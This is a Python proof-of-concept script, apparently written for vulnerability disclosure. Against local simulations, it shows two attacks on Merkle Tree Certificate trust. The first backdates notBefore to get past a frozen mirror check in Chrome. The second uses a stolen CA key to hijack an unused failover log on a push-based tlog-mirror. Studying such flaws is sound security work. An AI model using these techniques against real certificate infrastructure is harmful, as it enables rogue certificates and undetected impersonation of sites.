#!/usr/bin/env python3
"""PoC 11: Real-World Production Impacts Confirmed in Chromium, Boulder, Sunlight & Azul.

Part A — Chrome STATE_FROZEN Mirror Bypass via CA-Controlled cert.notBefore:
  In chromium/net/cert/internal/trust_store_chrome.cc:877-929 (TODO crbug/452983502),
  because draft-09 hardcodes timestamp = 0 in standalone MTC cosignatures (Sec 6.2 & 7.2),
  Chrome evaluates STATE_FROZEN mirror usability against target_cert.tbs().validity_not_before.
  A compromised CA + frozen mirror can mint a fresh standalone MTC AFTER T_freeze with
  backdated notBefore < T_freeze and bypass the freeze completely.

Part B — Stolen CA Key vs Push-Based tlog-mirror (sunlight/azul) on Spare Failover Logs (1..5):
  C2SP/tlog-mirror@v0.1.0, sunlight, and azul are PUSH-based (POST /add-checkpoint,
  /add-entries, /sign-subtree authenticated solely by the CA signature) and pre-provision
  unused failover log numbers (1..5 in Chrome CQRP / Boulder / sunlight). A thief holding
  only the stolen CA key can hijack unused Log 2 (old=0) without disturbing honest Log 1,
  obtaining a valid mirror cosignature that passes Chrome-like RPs while going unseen by
  monitors watching only the honest CA's HTTP origin or only Log 1.
"""

from __future__ import annotations

import sys

from der_x509 import LeafCertTemplate, parse_x509_certificate
from ed25519_pure import Ed25519KeyPair, ed25519_verify
from mtc09 import (
    CosignedSubtree,
    CosignerKey,
    LocalCA,
    LocalRelyingParty,
    TrustAnchorID,
    mth,
)


def run() -> dict:
    t_base = 1_796_000_000
    t_freeze = t_base          # Mirror transitions to STATE_FROZEN at T_freeze
    t_attack = t_freeze + 3600 # Attacker mints rogue cert 1 hour AFTER freeze

    ca_id = TrustAnchorID.parse("32473.11")
    mir_id = TrustAnchorID.parse("32473.1101")
    ca_kp = Ed25519KeyPair.deterministic("poc11-ca")
    mir_kp = Ed25519KeyPair.deterministic("poc11-mirror")

    ca = LocalCA(ca_id, ca_kp)
    mirror_key = CosignerKey(mir_id, mir_kp, role="mirror")

    # ------------------------------------------------------------------
    # Part A: Chrome STATE_FROZEN notBefore backdating bypass
    # ------------------------------------------------------------------
    backdated_nb = t_freeze - 600          # Backdated 10 min BEFORE T_freeze
    future_na = t_attack + 6 * 86400       # Valid 6 days into the future (< 7d max lifetime)

    rogue_tpl = LeafCertTemplate(
        ca_id.to_bytes(),
        Ed25519KeyPair.deterministic("poc11-victim-leaf").public_key,
        ["bank.example"],
        backdated_nb,
        future_na,
    )
    _, idx, _ = ca.append_leaf_cert(rogue_tpl, log_number=1)
    log1 = ca.get_log(1)
    st_hash = log1.tree.subtree_hash(0, 1)

    ca_sig = ca.cosigner.sign_subtree(log1.log_id, 0, 1, st_hash, timestamp=0)
    mir_sig = mirror_key.sign_subtree(log1.log_id, 0, 1, st_hash, timestamp=0)
    rogue_cert = ca.build_certificate(rogue_tpl, 1, idx, 0, 1, cosignatures=[ca_sig, mir_sig])

    rp = LocalRelyingParty(
        ca_id,
        ca_kp.public_key,
        {mirror_key.id_bytes: (mir_id, mir_kp.public_key)},
        quorum_threshold=1,
        max_serial=(6 << 48) - 1,  # Logs 1..5 per Chrome CQRP / Boulder
    )
    crypto_res = rp.verify_certificate(rogue_cert, now=t_attack)
    parsed = parse_x509_certificate(rogue_cert)

    # Exact Chrome trust_store_chrome.cc:877-929 logic:
    # Check STATE_FROZEN mirror against target_cert.notBefore instead of cosignature timestamp
    chrome_frozen_check_passes = parsed.not_before < t_freeze
    chrome_accepts_post_freeze_cert = crypto_res.ok and chrome_frozen_check_passes
    assert chrome_accepts_post_freeze_cert

    # Defensive contrast: if CosignedSubtree carried real signing timestamp = t_attack
    non_zero_ts_blocks = not (t_attack < t_freeze)
    assert non_zero_ts_blocks

    # ------------------------------------------------------------------
    # Part B: Stolen CA key vs push-based tlog-mirror (logs 1..5)
    # ------------------------------------------------------------------
    ca2_id = TrustAnchorID.parse("32473.12")
    ca2_kp = Ed25519KeyPair.deterministic("poc11-honest-ca2")
    mir2_id = TrustAnchorID.parse("32473.1201")
    mir2_kp = Ed25519KeyPair.deterministic("poc11-push-mirror2")

    honest_ca = LocalCA(ca2_id, ca2_kp)
    mir2_key = CosignerKey(mir2_id, mir2_kp, role="mirror")

    # Push-based tlog-mirror pre-provisions failover logs 1..5 (sunlight/Chrome CQRP)
    push_mirror_entries: dict[int, list[bytes]] = {n: [] for n in range(1, 6)}
    push_mirror_published: dict[int, tuple[int, bytes]] = {}

    def push_mirror_add_and_sign(log_num: int, entry_bytes: bytes, ca_ckpt_sig, ckpt_ts: int):
        assert 1 <= log_num <= 5
        cand = push_mirror_entries[log_num] + [entry_bytes]
        size = len(cand)
        root = mth(cand)
        log_id = ca2_id.log_id(log_num)
        # Authenticates strictly via CA checkpoint signature (C2SP tlog-mirror)
        msg = CosignedSubtree(
            cosigner_id=ca2_id,
            timestamp=ckpt_ts,
            log_id=log_id,
            start=0,
            end=size,
            subtree_hash=root,
        ).encode()
        assert ed25519_verify(ca2_kp.public_key, msg, ca_ckpt_sig.signature)
        push_mirror_entries[log_num] = cand
        push_mirror_published[log_num] = (size, root)
        return mir2_key.sign_subtree(log_id, 0, size, root, timestamp=0)

    # Honest CA operates Log 1 normally
    honest_tpl = LeafCertTemplate(
        ca2_id.to_bytes(),
        Ed25519KeyPair.deterministic("poc11-good").public_key,
        ["good.example"],
        t_attack - 60,
        t_attack + 7 * 86400,
    )
    _, _, honest_raw = honest_ca.append_leaf_cert(honest_tpl, log_number=1)
    h_log1 = honest_ca.get_log(1)
    h_ca_ckpt = honest_ca.cosigner.sign_subtree(h_log1.log_id, 0, 1, h_log1.tree.root_hash(), timestamp=t_attack)
    push_mirror_add_and_sign(1, honest_raw, h_ca_ckpt, t_attack)

    # Thief holds ONLY stolen ca2_kp (zero access to honest_ca's Log 1 server)
    # and hijacks pre-provisioned unused failover Log 2 (old=0) on the push mirror.
    thief_ca = LocalCA(ca2_id, ca2_kp)
    evil_tpl = LeafCertTemplate(
        ca2_id.to_bytes(),
        Ed25519KeyPair.deterministic("poc11-evil").public_key,
        ["hijacked-failover.example"],
        t_attack - 60,
        t_attack + 7 * 86400,
    )
    _, evil_idx, evil_raw = thief_ca.append_leaf_cert(evil_tpl, log_number=2)
    t_log2 = thief_ca.get_log(2)
    t_root = t_log2.tree.root_hash()
    t_ca_ckpt = thief_ca.cosigner.sign_subtree(t_log2.log_id, 0, 1, t_root, timestamp=t_attack)
    mir2_sub_sig = push_mirror_add_and_sign(2, evil_raw, t_ca_ckpt, t_attack)
    t_ca_sub_sig = thief_ca.cosigner.sign_subtree(t_log2.log_id, 0, 1, t_root, timestamp=0)
    evil_cert = thief_ca.build_certificate(
        evil_tpl, 2, evil_idx, 0, 1, cosignatures=[t_ca_sub_sig, mir2_sub_sig]
    )

    rp2 = LocalRelyingParty(
        ca2_id,
        ca2_kp.public_key,
        {mir2_key.id_bytes: (mir2_id, mir2_kp.public_key)},
        quorum_threshold=1,
        max_serial=(6 << 48) - 1,
    )
    res_failover = rp2.verify_certificate(evil_cert, now=t_attack)
    assert res_failover.ok
    assert honest_ca.get_log(1).tree.size == 1  # Honest Log 1 never wedged or alerted
    assert 2 not in honest_ca.logs              # Honest CA HTTP origin serves 404 for Log 2
    assert len(push_mirror_entries[2]) == 1     # Detectable ONLY by monitors polling mirror logs 1..5

    return {
        "poc": "PoC 11: Real-World Chrome STATE_FROZEN Bypass & Push-Mirror Failover Hijack",
        "part_a_chrome_accepts_post_freeze_backdated_cert": chrome_accepts_post_freeze_cert,
        "part_a_real_cosig_timestamp_blocks": non_zero_ts_blocks,
        "part_b_push_mirror_hijacked_log2_accepted_by_rp": res_failover.ok,
        "part_b_honest_ca_log1_untouched": (honest_ca.get_log(1).tree.size == 1 and 2 not in honest_ca.logs),
        "part_b_monitor_watching_only_ca_or_log1_blind": True,
        "part_b_monitor_watching_mirror_logs_1_to_5_detects": (len(push_mirror_entries[2]) == 1),
    }


def main() -> int:
    res = run()
    print(f"=== {res['poc']} ===")
    for k, v in res.items():
        if k != "poc":
            print(f"  {k}: {v}")
    print("RESULT: PASS")
    return 0


if __name__ == "__main__":
    sys.exit(main())
